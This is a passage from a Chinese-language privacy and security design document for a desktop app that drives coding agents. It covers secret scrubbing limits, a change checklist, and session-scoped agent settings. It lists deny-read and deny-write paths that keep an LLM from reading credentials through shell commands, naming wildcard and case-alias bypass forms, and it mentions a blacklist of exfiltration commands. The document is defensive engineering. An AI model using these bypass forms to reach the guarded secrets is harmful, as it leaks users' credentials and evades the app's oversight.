或自由文本。启动前的 legacy picker 不再用于提交：非 Windows legacy 列表会过滤 Read Only，legacy auto 还会经 `UpdateApprovalsReviewer` 写入全局 `approvals_reviewer`，不符合当前实例边界；直参建立 thread 后，服务发现 picker 可以显示 Read Only，允许用于只读核验。新路径走 thread-scoped 更新，核验优先读新鲜 `/status` 的 `Permissions:` 行（`Workspace (Ask for approval)` / `Read Only (Ask for approval)`，逐字相等），不足时重开 picker 只读目标行的 `(current)` 并证明关闭；受理文案与输入回显都不算生效证据。两个目标及 auto → read only → auto 往返均证明 A 改、并发 B 不变、全新 C 默认不变、`config.toml` 逐字未变且没有任何默认权限写入。`.codex/tui-thread-reference-capabilities/` 仅作为运行态产物目录纳入白名单，近似前缀目录、配置和默认值文件仍不放行。Claude Code 2.1.319 的 `/effort` 新帧允许档位行尾部精确附加 `Tab to toggle`（ruler 同行可有 `Ultracode off`），解析只剥离该精确后缀，其它非档位 token 仍整行拒绝；提交继续只用 `s`。2026-11-09 Sonnet 5.5 隔离验收 medium → xhigh，A 改、并发 B / 全新 C 保持 medium、`settings.json` 逐字未变。OpenCode 模型已在隔离环境 OpenCode 1.19.5 上取得三实例证据：走 `/models` 对话框 —— 该对话框的**行焦点用背景色渲染**（纯文本画面里没有焦点标记，「当前模型」标记 `●` 也**不等于**焦点），所以焦点证据只能来自**样式帧**（正文 + 逐格背景 + resize 代际，**同一把网格锁、同一帧**读出，样式与正文不进 IPC / 日志 / 审计 / 持久化）。目标行由**完整行锚点**（`provider 名 (模型 id)`）唯一定位，`model_target(alias)` 必须在**开 picker 之前**解析出完整 provider×model 目标（解析失败 → 字段级 unsupported、**连 picker 都不开**）；提交前必须确认弹层里**唯一**的 focused-row 背景落在目标行上，焦点缺失 / 不唯一 / 样式陈旧 → **零提交**；目标不在可见区时用对话框自带的 `Search` 框（过滤词=完整行锚点）把它捞进来 —— 该路径有真机证据：隔离环境里把目标挤出可见区后，输入确实落在搜索框里、过滤后目标行唯一（搜索框那一行的回显被排除在「目标行」之外）、焦点落在目标行，且只改 A。带 variants 的模型提交后若出现 `Select variant` 二级弹层，只有完整原生结构证明 `Default` 是唯一焦点才允许再次 Enter，并须证明弹层关闭后才可核验或执行后续字段，不得把 `/models`、Ctrl+T 或其它输入写进该弹层。核验优先读**新鲜状态栏**的模型段（完整行锚点），不足时**重开对话框**读目标行的 `●` 当前标记；**重开的核验对话框也必须登记**（关不掉时由字段收尾的清理负责 —— 不留一个没人管的模态弹层给后面的字段，它们会把正文打进那个弹层里）。session-only 由 A 改、**与 A 并发运行**的 B 不变、全新默认 HOME 的 C 仍是默认、`opencode.json` 逐字未变且无任何默认模型写入共同证明。OpenCode 思考档位默认保留 `options.reasoningEffort`，有效集合写为 `variants.<档位>.reasoningEffort` 对象；尚未选择 variant 时，必须在同一份模型库快照中核验当前模型与有效集合，写入和读取两侧显式按字典序排列并预判首项，随后立即读回，模型或集合不明均零写入。2026-11-09 真机覆盖未选择 → xhigh 与换模型后未选择 → low，A 改、并发 B / 全新 C 不变、`opencode.json` 逐字未变。隔离 profile 另**只读**放行**系统时区库**（`/private/var/db/timezone`）—— bun 编译的 opencode 读不到它就 `SIGTRAP` 崩溃；该路径是只读 OS 数据，不含用户文件 / 凭据，钥匙串、网络与其它读面一律未放宽。不把安装包元信息或静态字符串当作新真机证据。

## 12. 已知限制 / 不做

- **多层嵌套编码仍是已知边界(2026-10-08 改写)** — 单层 base64 / hex
  编码的 secret 已由 encoded-secret 解码重扫层覆盖(§7.9:解码后过
  Tier-0 具体模式集,命中才整段 redact);**双层及以上嵌套编码**
  (base64(base64(secret)) 等)刻意不递归(深度 1),仍是已知限制。
  scrubber 终究是 regex 系的 defense-in-depth:不指望它兜底,指望
  policy 黑名单把出口命令先拒了
- **LLM 上下文在 LLM 端** — 我们 scrub 了发出去的内容,但 LLM 提供商
  自己的服务端日志 / 缓存策略我们管不着。选 Ollama 路径可彻底消除这一层
- **API Key 仍在 LLM 鉴权 header** — 这是协议设计,不可避免。但不进
  request body,审计日志也不记
- **trusted read 一旦放行就是整文件** — 你放一个 1MB log 进
  `~/.kaya/`,LLM 能 `cat` 整篇。scrubber 仍跑,但如果
  log 里有 1MB 随机数据,sed/grep 会把整篇带进 LLM context 撑爆 token
  预算 — 后果是任务失败,不是泄漏
- **用户在 terminal 里直接输入的命令不受任何门拦截** — 这是设计决策
  (用户的 shell 用户的责任),不是漏洞
- **图片能力刻意收窄(2026-10-02)** — 不做拖拽上传 / 图片标注 / 图片生成
  与编辑;不做自动粘贴进 agent 输入框(terminal_write 是文本通道,物理不
  支持)——「发送给 agent」按钮只把 `~/.kaya/tmp-images/` 下的**绝对路径**
  文本交接给被驾驶的编程 agent,由它自行读文件,agent 是否支持读图不在
  kaya 判定范围内
- **仅支持 macOS 桌面版（Linux 桌面版未发布，Windows 版已下架）** — 当前桌面版仅发布 macOS Universal
  (历史上曾维护 Windows x64 移植,Windows 语义层记录见 §5.3);Linux 仅 kaya-cli 支持
- **代理不做系统代理 / PAC / 自动探测(2026-10-30)** — 只有「关闭」与
  「手动代理」两种状态;不读取 macOS 系统代理设置、不解析 PAC、不按域名
  自动选不同代理,也不提供忽略 TLS 证书错误的开关。应用代理只作用于
  kaya 自身出站请求,与 Shell / Terminal 完全隔离(§2 代理边界)
- **网关启停救不了运行中的 agent(2026-10-13,声明为预期行为)** —
  退出写回 / boot 对账修复的是「未来启动的 agent」的配置;网关停止
  或 kaya 崩溃时**正在运行的** agent 进程(env 已注入网关地址)仍指向
  死端口,请求失败直到用户重启该 agent。kaya 被强kill时连写回机会都
  没有,死配置窗口 = 下次启动 kaya 时 boot 对账自愈(§7.11)。另外
  网关 Phase 1 的 PII 检测**不含 IP 地址类**(拍板偏差,理由与后果见
  §7.11 末段)

---

## 13. 修改隐私相关代码时的检查清单

每改一处,都至少要:

- [ ] Rust 端 + TS mirror **同时改**(否则 audit judge Pass 1 报漂移)
- [ ] 涉及新 secret 类别:加 cargo 单测 + vitest 单测
- [ ] 涉及 scrub level 映射:`scrub.rs::frontend_name_to_scrub_level`
      头注释要更新
- [ ] 涉及 placeholder 格式:`scrub.rs` 和 `scrubber.ts` 两处 placeholder
      构造点同步
- [ ] 涉及用户输入 pipeline 改:`userInputGuard.ts` (前端) +
      `user_input_guard.rs` (Rust) + `input_guard.rs` (CLI) 三处同步
- [ ] 涉及记忆子系统（`crates/kaya-core/src/memory/`、Codex 记忆命令、
      检索/注入外发面):同步更新 §8.1,`docs/PRIVACY.en.md` 双语对齐
- [ ] 涉及模型网关(`crates/kaya-core/src/gateway/`、
      `src-tauri/src/gateway_tauri.rs`):令牌化检测规则与 Chat scrub
      同源(`scrub.rs::gateway_rules`,规则演进仍守「Rust 表 + TS 镜像
      同 PR」纪律);**审计零内容**与「占位 token / `kaya/<slug>`(存量
      `kaya/<legacy_entry_id>` / `kaya/<provider_id>`)别名绝不出网关」是
      硬不变量,改动必须保住它们
      的测试;同步更新 §7.11(含 en 镜像)
- [ ] 改完跑 `npm test && npm run test:rust:workspace` 全绿
- [ ] 更新 `docs/PRIVACY.md` 涉及的部分(如果改了"已知限制"或"测试覆盖",
      文档要反映)
- [ ] 发版前(每版一次,2026-10-09 起):对照 **OWASP Top 10 for Agentic
      Applications** 当前版(ASI01–10,2025-12 首版,配套资源季度更新,
      genai.owasp.org——对照时用当前版,不要凭记忆)逐条过本版 diff 的
      新增能力面(新工具 / 新渠道 / 新落盘域 / 新外发路径);发现的差距
      修复或写明理由记录在案(release skill 步骤 1 同源执行)

---

## 14. 一句话总结

> 使用桌面 Chat 前，请检查所选项目和 `~/.kaya/` 下的文件。模型可能通过脱敏后的工具输出收到文件内容。受限入口的权限范围更小。

### 版本范围复审补强(2026-10-22)

- `agents/`、`agent-state/`、`gateway/`、`agent-config-snapshots/`、`agent-tune/`、`usage/` 加入控制面拒写目录:trusted download 与 shell 重定向一律拒写,包括可含 hooks 的 Claude 启动隔离配置。macOS/Windows 的目录名比较忽略大小写,防同一目录的大小写别名绕过。Rust 与 TS policy 镜像同步,内置数据目录清单有拒写完整性测试。
- `agents/`、`gateway/` 与 `agent-config-snapshots/` 加入 IM 渠道回合敏感拒读子树(该闸只在 IM 回合置位,远程 SPA 不在内;跨机协同 v2 远端节点不运行 LLM 亦无通用文件读取入口),`model-library.json`、原子写临时文件 `model-library.kaya-tmp` 及备份/迁移留底也拒读,阻止经 `run_shell` 读取隐私明细、用户 env 与自定义请求头原值;沿用敏感读闸对显式路径、管道操作数、重定向输入、内容计数和隐式递归 cwd 的覆盖。桌面/CLI trusted-read 的既有授权范围不变。明细查询命令不主动把原文注入 LLM;本机用户显式通过 trusted-read 读取仍服从该既有边界。
- 云端用量上传的**本机状态**(`~/.kaya/usage/upload-<部署>.json` 及其原子写临时文件 `usage/upload-<部署>.json.tmp`,含 account_id / device_id / 供应商维度映射;**2026-10-30 起按部署分** —— cn / intl 两套独立的云端与账号各持一份,旧版共享的 `usage/upload.json` 只作一次性迁移源)加入 **IM 渠道回合**的敏感拒读名单(该闸只在 IM 回合置位;远程 SPA 发的回合复用桌面上下文,跨机协同 v2 远端节点不运行 LLM 亦无通用文件读取入口或 `run_shell`,均不在内 —— 见 §4.7 的「如实口径」):trusted-read 命中这两个**精确路径**一律 `[policy:trusted-read-miss]` 拒,大小写口径沿用同一套(macOS / Windows 小写化、Linux 大小写敏感)。**`usage/` 子树按「只放行用量事件文件」逐路径判定**:目录本体(显式路径 `grep -r x ~/.kaya/usage` 的递归读、cwd = 该目录的裸递归搜索)、状态文件、原子写临时文件、跨进程锁文件,以及一切会匹配到状态文件的**通配形态**(`~/.kaya/usage/*` / `upload.json*` / `upload-*.json*` —— 词法层无法展开通配符,只禁精确路径挡不住)一律拒;**用量事件文件**(`usage/events-YYYY-MM-DD.jsonl`,只含计数与 provider / model 标识)照常可读,整个 `usage/` 子树**不进**敏感目录清单。桌面/CLI trusted-read 的既有授权范围不变。
- 网关恢复次数记录在后台等待同请求的 tokenize 记录写完再追加,不阻塞响应;测试可禁用明细落盘或注入临时目录,避免写开发者真实数据。

- API key 更新事务：更换/清除前先在模型库写入仅含 provider id 的 `credential_pending` 标记,成功提交 provider 时同次清标。失败回滚并读回;未确认恢复则保留标记,重启后也拒绝出站读取,须显式重新输入或清除 key 后保存。远程 BYOK 回退及前端密钥回填(包括审计 judge 所用内存 key)同受此闸约束;安全拒读时不回落 legacy/内存 key。已存供应商普通编辑不重写自动回填 key。沿用单进程模型库锁契约,不宣称跨进程原子提交。
- 凭据与目标一致性补强：锁外 API key 请求准备在同一模型库锁内校验 provider 快照并读 key；长活 IM/辅助 client 每次请求重解析目标。生产 OAuth 刷新/提交在取消等待后继续持锁落定，退出登录须等待提交后删除；已开始的系统凭据写入不声称可被强停。

统一Keychain vault的新版本写入在 `~/.kaya/vault-locks/` 持久控制文件上使用跨进程文件锁，按实际service/account（含隔离dev namespace）区分；目录0700、文件0600，文件名仅编码非敏感namespace，不含凭据。锁覆盖版本检查、迁移与全部legacy源清理、读取、修改、写入和读回重试，等待至多2秒，失败不写vault；锁文件不删除，进程退出自动释放。此目录属于Rust/TS policy拒写控制面，并从诊断导出排除。旧二进制不遵守新锁协议，跨旧版本并发仍无法提供CAS保证。vault继续使用flat string-map与字符串schema元数据；未知版本或坏版本类型阻断写入，不按损坏空map自愈。

当前源码属性计数已同步上表；历史重数段落仅记录当时快照。

### 当前本机凭据、恢复与运行时边界

本机菜单或 Agent 详情触发的新终端启动与自动派发独立。仅同一新 PTY 的首次非空票可能写入目录命令加一个 CR；不发送清行键。已写入与已观察到对应前台实例分开，证据不足不重放。启动诊断只含阶段、Agent ID、pane ID 和试次 ID，无命令、cwd、PATH、屏幕或凭据。

终端粘贴只读取当前粘贴事件提供的纯文本，不在快捷键触发后异步读取系统剪贴板。若事件已取消、焦点离开终端输入框、弹窗接管输入或活动 pane 与会话不再匹配，终端不会读取该事件的文本或将其发往 PTY。终端输入诊断（包括开发版控制台）只记录事件类型、状态、长度等元数据，不记录粘贴、键入或输入法提交的正文。前台程序自行回显的内容属于终端输出，仍按终端滚动历史规则处理。

未加括号的粘贴在每个输入请求中附带 `raw_paste: true`。该标志只用于区分正文与协议标记，不授予取消或解除隔离的权限。正文中的起止标记不改变同实例的粘贴开闭状态。

多块粘贴使用随机批次 ID、块序号和总块数关联同一次事件。Rust 在内存中核对首块对应的前台实例、模式和下一张票，不额外缓存正文。检测到前台实例变化或中间块未送达时，剩余块不再写入，已送达部分无法撤回。批次信息不写入日志、审计、IPC 回包或 sessionStorage。弹窗接管键盘时，终端备用输入框也不会把复制、粘贴快捷键编码为控制字节发给后台程序。

Windows 多块粘贴还会核对会话进程子树。仅从既有进程快照提取有界的 PID、父 PID 和启动时间，在内存中比较，不保留命令行或路径，不进入 IPC、日志、审计或持久化。每块（含尾块）取得写锁后再次核对既有观察，缺证（包括根进程父 PID 无效）或观察到变化时停止写入，不增加进程轮询。复制被拒时只显示固定提示，不展示选区或系统错误正文。

用户输入渠道的 bracketed paste 恢复仅维护有限的标记前缀、开闭/不确定状态和单个实例身份，均为纯内存元数据；不保留粘贴正文，不落盘、不进入日志、审计、IPC 回包或 sessionStorage。仅独立人工单字节 Ctrl+C 可在同实例存在可能未闭合粘贴时，于同一恢复票、lease 和 writer 锁内发送固定 `ESC[201~` + Ctrl+C；等待旧在途写结束，真实写入及 flush 成功后仅按原票 epoch 解除隔离，失败或超时继续隔离。跨 target 不补旧结束标记，不重放正文、不补 Enter。此状态只覆盖用户输入渠道，不承诺跟踪全部 writer；恢复表示协议结束与取消键已递交，不证明应用已清空输入。

模型库的 `.bak`、`.migrated-v1-*`、`.migrated-protocols-*` 三类留底都可能含端点、自定义头等准敏感原文；仅留本机，用户可手动删除，当前没有自动保留期。OAuth 包的可选 `account_id` 仅用于 ChatGPT，随 access/refresh token 包同存系统 keychain，不只在内存；不出凭据 IPC、不进日志或审计。

删除凭据边界(PR #203，2026-11-23)：已保存供应商的删除只走版本化 preflight，冲突 / 过期拒绝时不碰任何凭据；用户确认删除尚未上推的旧 Chat 条目（历史 `m_` id）只清理本条专属 keychain key（`llm_api_key_<m_id>`，经同一 renderer 内逐 ID 内存单飞票与上推迁移 / 显式保存 / legacy 复制前移互斥，删除后到达的迟到回包不得复写），不清旧共享键 `llm_api_key`、不碰 `p_` 键与 OAuth，也不读取 / 显示 / 记录密文；keychain 拒绝时保留旧条目并给出可重试的可见错误。上推成功（`m_`→`p_`）遗留的无从属旧键不做自动回收，属后续卫生项。

消息可选 `turn_identity` 是精确生命周期锚，只有 Tauri stamping；本机四个恢复 IPC 使用它与活动 lease、32 个完成投影核对，不靠 TTL 猜活回合。部分快照未列 holder 不表示其已终止。此恢复 metadata 自 store v69 起保留在本地，provider 消息经显式转换不携带它。

store v72 在 `localStorage` 的 `kaya` 中新增 `pendingChatThread`（旧版迁移为 `null`），保存本机会话、底层对话、首发尝试身份及可选的不透明线程指纹，或记录绑定已失效。指纹不是授权凭据，不发给模型。`/sessions` 只显示归属匹配线程的正文。打开和首次发送文字时均核对路由、工作区、权限与擦除代际。重载或明确拒绝不会解除首发约束，只有对应的提交回执能确认续聊。失配时须重新打开或新建会话。

运行时配置每字段最多32步、总96步，共享45秒请求预算；30秒字段预算在扣除为后续字段保留的有界份额后只取剩余时间（预留只保证后续字段的执行机会，不保证多字段全部成功）。Claude 模型 picker 的列表导航另有**独立 48 步**上界（只放宽方向键；共享字段步数仍是32步，picker 重开 / 提交等仍占共享预算、不占列表 48 步），用尽即 fail-closed。身份与目录取证同 deadline 单飞，诊断另有单飞等待；即时投影仅用内存 registry 与 verified 字段并 scrub，常规 watcher 仍补全库与 hook。读失败清 verified/UI 投影而保留 roster 身份；IdleProof 仅内存绑定实例、帧和 resize，无年龄门槛。Codex 本次新增的精确档位拒绝只回传安全模型别名与闭集内的可用枚举，终端原文不进 IPC、日志、审计、诊断或持久化；证据仅存当前 pane / 实例的易失队列记录，换代即失效。它只收窄当前实例的候选，不自动选档，也不自动改写全局模型声明；配置优化只以模型库元数据做确定性冲突检查。

用户输入 session 级 decimal u64 序号、同步 Channel 仅真实写完确认；后端 FIFO 64票/256KiB、调用50秒，sessionStorage 最多128条 sessionId/seq 无正文元数据。gap/overflow/未知 cleanup 隔离后仅显式手动独立 Ctrl+C 成功或真实 PTY 替换恢复，旧票/旧 Ctrl+C 不写新实例。零字节写入且慢采样稳定确认前台换成不同实例时，只拒绝当前票而不新增隔离，既有隔离不会被清除；身份未知、清理键已写或真实写失败仍按隔离处理。macOS 前台进程组组长已退出并被回收（如 `ls -lt | less` 的 `ls`）时，输入身份经 `sysctl(KERN_PROC_PGRP)` 定向枚举**该前台进程组**的存活成员，按启动时间与 pid 确定性选最新成员作为身份锚，候选仍走原身份读取路径复核，选中成员本身为跨 UID 存活进程时，直接交互输入可经该成员原有的 `KERN_PROC_PID` EPERM 回退取得身份，严格采样路径仍不借 sysctl 可读性放行，xterm 自动应答等来源规则不变，无候选或不可读保持身份未知并隔离；该枚举只读取进程 id 与启动时间元数据，固定有界缓冲，不读取进程参数或任何内容，不新增落盘或外发。组长存活（含跨 UID 前台程序）时各输入路径行为不变。续聊输入仍先要求 shell idle，快样本在切换瞬间身份不明时也继续隔离。Windows 新PTY须在返回 session_id / 注册写通道前，由同源单飞 watcher 在最多5秒内提供该 session/domain 的首个有效身份样本；失败仅清理本次会话并进入前端可重连路径，initialCommand 保留。迟到旧域样本不能就绪新域，ready 不解除既有隔离；运行中身份未知仍暂拒，2秒取证后再 Ctrl+C；未真机或交叉编译。Kimi Permission 已在隔离环境 Kimi Code 2.5.0 取得三实例 session-only 证据（A 改 / 与 A 并发运行的 B 不变 / 全新默认 HOME 的 C 仍是默认 / 稳定基线后的配置清单差异只落在日志·缓存白名单内且无任何默认值写入），后端执行表、适配器与前端控件一致开放；当前状态为 Plan 时字段级 unsupported、零按键（不擅自退出 Plan）。Kimi model/thinking 与 Claude 三项保留。Codex 模型已在隔离环境 codex-cli 0.166.0 取得三实例 session-only 证据：走当前会话直参 `/model <已校验的 kaya/<slug> 别名>`（不发裸 model id / 显示名），提交后以**新鲜 `/status`** 的模型值核验（必须逐字等于目录里的完整行锚点 `provider 名 (模型 id)`）；不足时重开 `/model` picker 核验（实测行形态 `› 2. <锚点> (current)  <锚点> (via Kaya)`，完整锚点确实在行里、当前标记在同一行；区域只认最后一次标题渲染，目标行还必须没在打开 picker 之前那一屏里出现过）；命令回显与历史 transcript 都不算证据；A 改 / 与 A 并发运行的 B 不变 / 全新默认 HOME 的 C 仍是默认 / 配置清单零差异且无任何默认模型写入，并且 codex 自己写出 `for this session only` 转写。Codex 的模型 / 思考强度已在 codex-cli 0.166.0 取得三实例证据；Permission 则在 0.167.0 改为 thread-scoped 闭集直参并完成两个目标与往返验收，不再使用会写全局 reviewer 的旧 picker。OpenCode 模型已在 OpenCode 1.19.5 取得三实例证据：走 `/models` 对话框（行焦点用背景色渲染 → 焦点证据只来自样式帧），目标行由完整行锚点 `provider 名 (模型 id)` 唯一定位，目标不在可见区时用对话框自带的 `Search` 框捞入；思考档位另有 variants 投影与首次选择的核验，未选择 → xhigh、换模型后未选择 → low 均通过。两者均由 A 改、并发 B 不变、全新 C 不变及配置文件逐字未变证明 session-only（详见 §11）。


### 托管终端宿主（`kaya-pty-host`，macOS 本地保活）

macOS 版的后台终端保活由纯本机守护进程 `kaya-pty-host` 承载：仅监听本机短路径 Unix Domain Socket（`<tmp>/kp-<12hex>/<12hex>.s`，父目录 `0700`），绝不开启任何 TCP/UDP 或回环网络端口。控制元数据与每宿主独立随机 256-bit 认证令牌保存在 `~/.kaya-host/pty-host/`（目录 `0700`，令牌与端点文件 `0600`），属于宿主保护路径，工作区命令与受限入口不可读写。每次建连双向核验同 UID 对端凭据（`getpeereid` / `SO_PEERCRED`）与常量时间令牌比对；热接回快照与滚动历史仅留存本机进程内存与原有 `0600` 磁盘路径，不进入日志、审计、遥测或持久化 store。常规退出（`⌘Q` / 红 `×`）仅解绑 UI 保留后台进程；用户可随时通过原生菜单「退出并结束所有终端」（`⌥⌘Q`）或设置页「结束全部后台终端」显式终止全部托管会话。
